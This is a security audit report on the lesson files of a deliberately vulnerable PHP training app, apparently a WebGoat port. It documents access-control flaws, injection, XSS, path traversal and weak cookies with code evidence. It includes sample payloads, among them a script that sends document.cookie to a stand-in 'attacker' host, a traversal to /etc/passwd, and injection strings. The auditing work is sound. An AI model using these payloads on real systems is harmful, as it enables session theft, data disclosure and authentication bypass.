
## challenges/single/AccessControlMatrix/index.php

### [HIGH] Broken Access Control – over-privileged "user" role
- **File**: `challenges/single/AccessControlMatrix/index.php:139`
- **CWE**: CWE-732
- **Evidence**:
```
\jf::$RBAC->Permissions->Assign($roleId2, $permId5);
...
if (\jf::Check($resource, $userId)) {
    $string .= "<span class='text-success'>Access Granted</span></h4>";
    if ($resource == "account_manager" && $userId != ($this->getUserId("Mark"))) {
        $this->setCompleted(true);
    }
}
```
- **Explanation**: In `reset()`, the ordinary `user` role (`$roleId2`) is assigned the `account_manager` permission (`$permId5`). As a result, any non-admin user with the `user` role passes `\jf::Check("account_manager", $userId)` and is granted access to a manager-only resource. The lesson’s own completion logic treats this as an unexpected access for non-Mark users, confirming the misconfiguration. An attacker can submit `user=Shivam` and `resource=account_manager` to obtain unauthorized access.

### [MEDIUM] Reflected XSS in user and resource parameters
- **File**: `challenges/single/AccessControlMatrix/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```
$string = "<h4>User $_POST[user] [".
    $userRoleTitle."] requested Resource $resource : ";
...
$this->htmlContent .= $string;
```
- **Explanation**: The `user` and `resource` POST parameters are interpolated directly into the generated HTML without any encoding or sanitization. An attacker can submit values such as `<script>alert(document.cookie)</script>` for either parameter, and the payload will be rendered and executed in the victim’s browser when the page is displayed. This can lead to session theft or arbitrary actions in the victim’s session.

## challenges/single/BusinessLayerAccessControl/index.php

### [HIGH] Missing authorization on Delete action (any authenticated user can delete arbitrary users)
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:91-105`
- **CWE**: CWE-862
- **Evidence**:
```
} elseif ($_POST['action'] == "Delete") {
    $loggedUser = $this->getSessionData(self::SESSION_NAME);

    if ($_POST['user'] == $loggedUser) {
        //User trying to delete himself. Error!!
        $this->addErrorMessage("Cannot delete itself");
    } else {

        $loggedInUserRole = $this->getRole($loggedUser);
        if ($loggedInUserRole == "employee") {
            $this->setCompleted(true);
        }

        $this->deleteUser($_POST['user']);
    }
}
```
- **Explanation**: The Delete action only prevents a user from deleting themselves. It never verifies that the logged-in user has the `admin` role before calling `deleteUser()`. Any authenticated user, including an `employee`, can submit a crafted POST request with `action=Delete&user=<target_id>` and delete any other user, including managers and admins. This is a business-layer access control bypass leading to unauthorized account deletion.

### [HIGH] Missing authorization on View action (IDOR exposes salary and credit card data)
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:87-89` (and `:202-205`)
- **CWE**: CWE-639
- **Evidence**:
```
} elseif ($_POST['action'] == "View") {
    $this->showScreen3();
    return true;
...
private function showScreen3()
{
    $userDetails = $this->getUsers($_POST['user']);
    ...
    <td>$userDetails[salary]</td>
    ...
    <td>$userDetails[cc_no]</td>
```
- **Explanation**: The View action uses the user-controlled `$_POST['user']` value directly and does not verify that the logged-in user is authorized to view that user's profile. Although the UI only shows an employee their own ID, an attacker can tamper with the POST body to request any user ID. This exposes other users' salary, credit card number, and card limit, constituting an IDOR/broken object-level authorization vulnerability.

## challenges/single/FailOpenAuthentication/index.php

### [HIGH] Authentication Bypass via Fail-Open Exception Handling
- **File**: `challenges/single/FailOpenAuthentication/index.php:78-91`
- **CWE**: CWE-703
- **Evidence**:
```php
try {
    if ($_POST['username'] == self::USERNAME && $_POST['password'] == self::PASSWORD) {
        // Login successful using valid credentials
        // Do nothing
    } else {
        // Login not successful. Delete the session, show the message
        $this->deleteSessionData(self::SESSION_NAME);
        $this->addErrorMessage("Invalid username or password");
    }
} catch (\Exception $e) {
    // Because of the exception session
    // is not deleted and Login in successful
    $this->setCompleted(true);
}
```
- **Explanation**: The credential check is wrapped in a broad `catch (\Exception $e)` block. The session is saved *before* the try block at line 76, and the catch block does not delete it. If an exception is triggered during the comparison, the user is treated as authenticated. A request that omits the `password` parameter (or otherwise causes a PHP warning/error converted to an exception by the framework) will reach the catch block, leaving the attacker’s chosen `username` in the session and bypassing authentication.

---

### [MEDIUM] Stored/Reflected XSS in Welcome Message
- **File**: `challenges/single/FailOpenAuthentication/index.php:121`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "<h4>Welcome $username.</h4><br>
<form method='POST'><input type='submit' name='logout' value='Logout' class='btn btn-default'></form>";
```
- **Explanation**: The `$username` value is taken from `$_POST['username']`, stored in the session, and later interpolated directly into HTML without escaping. If an attacker triggers the fail-open path with a username such as `"><script>alert(document.cookie)</script>`, the payload is rendered in the victim’s browser when the welcome message is displayed. This allows session cookie theft, phishing, or other client-side attacks.

---

### [MEDIUM] Hardcoded Credentials
- **File**: `challenges/single/FailOpenAuthentication/index.php:31-32`
- **CWE**: CWE-798
- **Evidence**:
```php
const USERNAME = "webgoat";
const PASSWORD = "webgoat";
```
- **Explanation**: Valid credentials are hardcoded in the source code. Anyone with access to the source (or who can guess the default values) can authenticate as the fixed user. Hardcoded credentials should never be used in production code; they should be stored in secure configuration or a secrets manager.

## challenges/single/ForcedBrowsing/index.php

### [HIGH] Forced Browsing / Missing Access Control on configuration page
- **File**: `challenges/single/ForcedBrowsing/index.php:64-66`
- **CWE**: CWE-425
- **Evidence**:
```php
if (preg_match("#/conf$#", $_REQUEST['__r'])) {
    $this->setCompleted(true);
    $this->showConfig();
}
```
- **Explanation**: The `__r` request parameter is fully attacker-controlled and is used directly to decide whether the configuration page is shown. There is no authentication, session, or authorization check before calling `showConfig()`. An attacker can simply request any URL where `__r` ends with `/conf` (for example `index.php?__r=/admin/conf`) to access the hidden configuration page. Since the page is described as allowing the admin password to be reset, this forced-browsing weakness can lead to unauthorized access to sensitive configuration functionality.

## challenges/single/ForgotPassword/index.php

### [HIGH] Hardcoded Administrative Credentials
- **File**: `challenges/single/ForgotPassword/index.php:32-34`
- **CWE**: CWE-798
- **Evidence**:
```php
const USERNAME = "admin";
const FAV_COLOR = "green";
const PASSWORD = "!sj@LHU88&2G";
```
- **Explanation**: The administrator username, password recovery answer, and password are hardcoded in the source code. Anyone who can read the source code (e.g., via repository access, backup disclosure, or local file disclosure) obtains valid admin credentials and the recovery secret. An attacker can directly authenticate as `admin` or use the password recovery form to retrieve the password without any legitimate identity verification.

### [MEDIUM] Reflected XSS in `username` Parameter
- **File**: `challenges/single/ForgotPassword/index.php:81`
- **CWE**: CWE-79
- **Evidence**:
```php
$message = "<br><h4>Dear $_POST[username], your password is ".self::PASSWORD." </h4>";
```
- **Explanation**: The value of `$_POST['username']` is concatenated directly into an HTML response without encoding or sanitization. An attacker can submit a crafted `username` value such as `</h4><script>alert(document.cookie)</script>`. Because the form is submitted via POST, the attacker can use an auto-submitting HTML form to make a victim issue the request. The injected script executes in the victim's browser, potentially allowing session hijacking, credential theft, or arbitrary actions in the victim's WebGoat session.

### [MEDIUM] Missing Rate Limiting / Brute-Forceable Password Reset
- **File**: `challenges/single/ForgotPassword/index.php:71-86`
- **CWE**: CWE-307
- **Evidence**:
```php
if (isset($_POST['submit'])) {

    if ($_POST['username'] == self::USERNAME && $_POST['color'] == self::FAV_COLOR) {
```
- **Explanation**: The password recovery form has no lockout policy, CAPTCHA, throttling, or account-based attempt limit. The only recovery secret is a static favorite color, which is low-entropy and guessable. An attacker can automate unlimited POST requests, trying common colors (e.g., `red`, `blue`, `green`, `black`, `white`) until the correct one is found, and then recover the admin password. This is a concrete authentication weakness enabling account takeover.

## challenges/single/HTTPOnly/index.php

### [MEDIUM] Session cookie set without HttpOnly flag
- **File**: `challenges/single/HTTPOnly/index.php:60`
- **CWE**: CWE-1004
- **Evidence**:
```
setcookie("unique2u", "SESSION-123456678", null, null, null, null, false);
```
- **Explanation**: The `unique2u` cookie is a session identifier, but the `httponly` parameter is `false`, making it readable by JavaScript. If an attacker can exploit any XSS flaw in the application, they can steal `document.cookie` and hijack the session. The later `setcookie` on line 76 only enables HttpOnly after a POST, leaving the default state insecure.

### [MEDIUM] Session cookie without Secure flag
- **File**: `challenges/single/HTTPOnly/index.php:60`
- **CWE**: CWE-614
- **Evidence**:
```
setcookie("unique2u", "SESSION-123456678", null, null, null, null, false);
```
- **Explanation**: The `secure` parameter is `null`/`false`, so the session cookie is transmitted over unencrypted HTTP connections. A network attacker can intercept the cookie and perform session hijacking. Line 76 also omits the Secure attribute.

### [MEDIUM] Hardcoded session identifier
- **File**: `challenges/single/HTTPOnly/index.php:60`
- **CWE**: CWE-798
- **Evidence**:
```
setcookie("unique2u", "SESSION-123456678", null, null, null, null, false);
```
- **Explanation**: The session cookie value is hardcoded to the same static string for every user. If this cookie is used for authentication or session state, any user or attacker who knows the value can impersonate another session. Session tokens must be generated randomly per session using a cryptographically secure random generator.

## challenges/single/HiddenFields/index.php

### [HIGH] Hidden field price parameter tampering allows arbitrary payment amount
- **File**: `challenges/single/HiddenFields/index.php:65`
- **CWE**: CWE-472
- **Evidence**:
```php
$amountCharged = $_POST['quantity'] * $_POST['price'];
$this->htmlContent .= "<h4>The total amount charged from your Credit Card: $amountCharged</h4>";

if ($_POST['price'] < 3000) {
    $this->setCompleted(true);
}
```
- **Explanation**: The `price` value is taken directly from the client-supplied `price` POST parameter, typically a hidden form field, and used to compute the charged amount with no server-side validation or authoritative price lookup. An attacker can intercept the request and change `price` to `1` (or `0`) and `quantity` to `1`, causing the application to charge an arbitrary amount. The `price < 3000` check is also trivially bypassed because it uses the same tampered value. In a real payment flow this would allow purchasing items for any price.

## challenges/single/LogSpoofing/index.php

### [HIGH] Reflected Cross-Site Scripting (XSS) in username output
- **File**: `challenges/single/LogSpoofing/index.php:67-73`
- **CWE**: CWE-79
- **Evidence**:
```php
$userName = urldecode($_POST['username']);

if (strpos($userName, "\n") !== false) {   // If the submission is correct
    $this->setCompleted(true);
    $userName = str_replace("\n", "<br>", $userName);   //To display a new line in HTML
}
$this->htmlContent .= " $userName";
```
- **Explanation**: The `username` POST parameter is URL-decoded and directly concatenated into `$this->htmlContent` without any HTML encoding or sanitization. An attacker can submit a value such as `%3Cscript%3Ealert(document.cookie)%3C/script%3E` (i.e. `<script>alert(document.cookie)</script>`) and it will be rendered as active JavaScript in the victim's browser when the lesson page is displayed. This is a classic reflected XSS vulnerability, allowing session hijacking, phishing, or arbitrary actions in the context of the application.

## challenges/single/NumericSQLInjection/index.php

### [HIGH] SQL Injection in station parameter
- **File**: `challenges/single/NumericSQLInjection/index.php:147`
- **CWE**: CWE-89
- **Evidence**:
```
return \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE station = ".$id); //Notice the concatenation
```
- **Explanation**: The `station` value from `$_POST['station']` is passed directly into `getWeatherInfo()` and concatenated into a SQL query without parameterization or escaping. An attacker can submit a value such as `101 OR 1=1` to return all rows, or use `UNION SELECT` to extract arbitrary data from other tables if the database user has sufficient privileges.

### [MEDIUM] Reflected Cross-Site Scripting in query preview
- **File**: `challenges/single/NumericSQLInjection/index.php:89`
- **CWE**: CWE-79
- **Evidence**:
```
$this->htmlContent .= "<div class='alert alert-warning'>
    SELECT * FROM weather_info WHERE station = $_POST[station]</div></div></div>";
```
- **Explanation**: The unsanitized `$_POST['station']` value is reflected directly into the generated HTML page. An attacker can submit a crafted value such as `<script>alert(document.cookie)</script>` as the `station` parameter; when the response is rendered, the script executes in the victim's browser context.

## challenges/single/PathBasedAccessControl/index.php

### [HIGH] Path Traversal allows arbitrary file read
- **File**: `challenges/single/PathBasedAccessControl/index.php:86-92`
- **CWE**: CWE-22
- **Evidence**:
```
$fileName = $_POST['file'];
$filePath = $allowedDir.$fileName;

if (file_exists($filePath)) {
    $this->htmlContent .= "$fileName<pre>";
    $this->htmlContent .= file_get_contents($filePath);
```
- **Explanation**: The `file` POST parameter is concatenated directly to `$allowedDir` without canonicalization, validation, or a `realpath()` check. An attacker can submit a value such as `../../../../etc/passwd` to escape the intended `files/` directory. Both `file_exists()` and `file_get_contents()` follow the traversal, and the file contents are returned in the page. This allows arbitrary disclosure of any file readable by the web server, including source code, configuration files, and credentials.

## challenges/single/SessionFixation/index.php

### [MEDIUM] Stored XSS in email content
- **File**: `challenges/single/SessionFixation/index.php:148`
- **CWE**: CWE-79
- **Evidence**:
```
$this->saveSessionData(self::SESSION_STAGE1, $_POST['content']); //Save the email contents
...
$this->htmlContent .= $emailContent;
```
- **Explanation**: `$_POST['content']` is stored in the session without sanitization and later emitted in `showStage2()` without HTML encoding. An attacker can submit a `<script>` or event-handler payload in the content (e.g., via a crafted form/CSRF). When the page reaches stage 2, the payload executes in the victim's browser session. This is a classic stored XSS due to missing output encoding.

### [MEDIUM] Reflected XSS via unsanitized server variables
- **File**: `challenges/single/SessionFixation/index.php:126`
- **CWE**: CWE-79
- **Evidence**:
```
$anchorWithURL = "<a href='//$_SERVER[HTTP_HOST]$_SERVER[REQUEST_URI]'";
```
- **Explanation**: `HTTP_HOST` and `REQUEST_URI` are derived from the HTTP request and embedded in an HTML attribute without any escaping. A crafted request containing a single quote in the URI (or a malicious Host header) can terminate the `href` attribute and inject an event handler/script. This results in reflected XSS when a victim opens the malicious URL.

### [LOW] Hardcoded credentials
- **File**: `challenges/single/SessionFixation/index.php:34-35`
- **CWE**: CWE-798
- **Evidence**:
```
const USERNAME = "Jane";
const PASSWORD = "tarzan";
```
- **Explanation**: The source code contains hardcoded credentials for the application's login. Anyone with access to the source can authenticate as Jane without knowing a secret. Even in a challenge context, hardcoded credentials are a security weakness; in a production deployment they would be a backdoor.

### [MEDIUM] Session fixation - no session regeneration after authentication
- **File**: `challenges/single/SessionFixation/index.php:83-91`
- **CWE**: CWE-384
- **Evidence**:
```
} elseif ($this->getSessionData(self::SESSION_LEVEL) == 2 && isset($_GET['SID'])) {
    // Correct submission of Stage 2
    $this->saveSessionData(self::SESSION_LEVEL, 3);
    $this->saveSessionData(self::SESSION_STAGE2, $_GET['SID']);
} elseif ($this->getSessionData(self::SESSION_LEVEL) == 3 && isset($_POST['stage3'])) {
    // Submission of Stage 3
    if ($_POST['username'] == self::USERNAME && $_POST['password'] == self::PASSWORD) {
        // Valid Login
        $this->saveSessionData(self::SESSION_LEVEL, 4);
```
- **Explanation**: The application trusts a client-supplied `SID` parameter and, after a successful login, does not regenerate the session ID. An attacker who can fixate a known session identifier before the victim authenticates can later use the same identifier to access the victim's authenticated session. The fix is to reject client-supplied session IDs and call `session_regenerate_id(true)` on authentication.

## challenges/single/WeakAuthenticationCookie/index.php

### [HIGH] Weak Authentication Cookie Allows Authentication Bypass
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:31`
- **CWE**: CWE-565
- **Evidence**:
```
const USERNAME3 = "alice";
const SALT = "12345";
...
private function encode($string)
{
    for ($i = 0; $i < strlen($string); $i++) {
        $string[$i] = chr(ord($string[$i]) + 1);
    }
    return strrev($string);
}
...
elseif ($_COOKIE[self::AUTH_COOKIE] == $this->encode(self::USERNAME3.self::SALT)) {
    $this->showWelcomeMessage(self::USERNAME3);
    $this->setCompleted(true);
}
```
- **Explanation**: The `AuthCookie` is not a random session identifier but a deterministic, trivially reversible encoding of `username + salt`. The salt is hardcoded in the source. An attacker can compute `encode("alice12345")` = `65432fdjmb` and set `AuthCookie=65432fdjmb` to be authenticated as `alice` without knowing a password. The same technique works for any username, and the encoding can also be reversed from any observed cookie to recover the salt and forge other users' cookies. This results in full authentication bypass / unauthorized access.

## challenges/single/XPATHInjection/index.php

### [HIGH] XPath Injection allowing authentication bypass and data disclosure
- **File**: `challenges/single/XPATHInjection/index.php:70`
- **CWE**: CWE-643
- **Evidence**:
```php
$employees = $xml->xpath("/employees/employee[loginID='$_POST[username]' and passwd='$_POST[pass]']");
```
- **Explanation**: The `username` and `pass` POST parameters are concatenated directly into an XPath expression without any sanitization or parameterization. An attacker can inject XPath metacharacters to alter the query logic. For example, submitting both fields as `' or '1'='1` transforms the query into `/employees/employee[loginID='' or '1'='1' and passwd='' or '1'='1']`, which evaluates to true for every employee. This bypasses the login check and causes the application to display all employee records including `loginID`, `accountno`, and `salary`. The same flaw can be used for blind XPath data extraction.

## challenges/single/XSS1/index.php

### [HIGH] Reflected Cross-Site Scripting (XSS) in PIN error message
- **File**: `challenges/single/XSS1/index.php:68-72`
- **CWE**: CWE-79
- **Evidence**:
```php
$pin = $_POST['pin'];

if (!is_numeric($pin) || (strlen($pin) != 3)) {
    $message = "Sorry, the pin '$pin' is Invalid";
    $this->htmlContent .= "<div class='text-center alert alert-danger'>$message</div>";
}
```
- **Explanation**: The `pin` parameter is reflected directly into the generated HTML without any escaping or sanitization. An attacker can submit a non-numeric PIN such as `<script>document.location='https://attacker/?c='+document.cookie</script>`; the `is_numeric()` check fails, so the value is placed into the error message and rendered in the victim’s browser. This allows arbitrary script execution in the context of the application, enabling session cookie theft, form data exfiltration, or further client-side attacks.

## challenges/single/XSS2/index.php

### [HIGH] Stored Cross-Site Scripting (XSS)
- **File**: `challenges/single/XSS2/index.php:78`
- **CWE**: CWE-79
- **Evidence**:
```php
if (isset($_POST['submit'])) {
    $this->addMessage($_POST['message']);
}
...
foreach ($allMessages as $message) {
    $this->htmlContent .= "<li>$message[message]</li>";
}
```
- **Explanation**: User-supplied input from `$_POST['message']` is stored in the database via `addMessage()` and later rendered directly into the HTML page inside `<li>` tags with no escaping or sanitization. An attacker can submit a payload such as `<script>alert(document.cookie)</script>` or an event handler like `<img src=x onerror=steal()>`; whenever any user views the message list, the script executes in their browser. Because the payload is persisted, this is a stored XSS vulnerability, allowing session hijacking, account takeover, or further phishing/attacks against other users.

## challenges/single/XSS3/index.php

### [HIGH] Stored/Reflected Cross-Site Scripting (XSS) via unsanitized `message` parameter
- **File**: `challenges/single/XSS3/index.php:62`
- **CWE**: CWE-79
- **Evidence**:
```
$this->addMessage($_POST['message']);
```
- **Explanation**: The `message` parameter from the POST request is passed directly to `addMessage()` without any HTML encoding, validation, or sanitization. The lesson framework renders messages added by `addMessage()` on the page, so an attacker can submit a payload such as `<script>alert(document.cookie)</script>` or `<img src=x onerror=alert(document.cookie)>` as `message`. When the page is rendered, the script executes in the victim's browser in the context of the session, potentially leading to session hijacking, account takeover, or arbitrary actions on behalf of the authenticated user. The application should apply output encoding such as `htmlspecialchars($message, ENT_QUOTES, 'UTF-8')` before rendering the message.
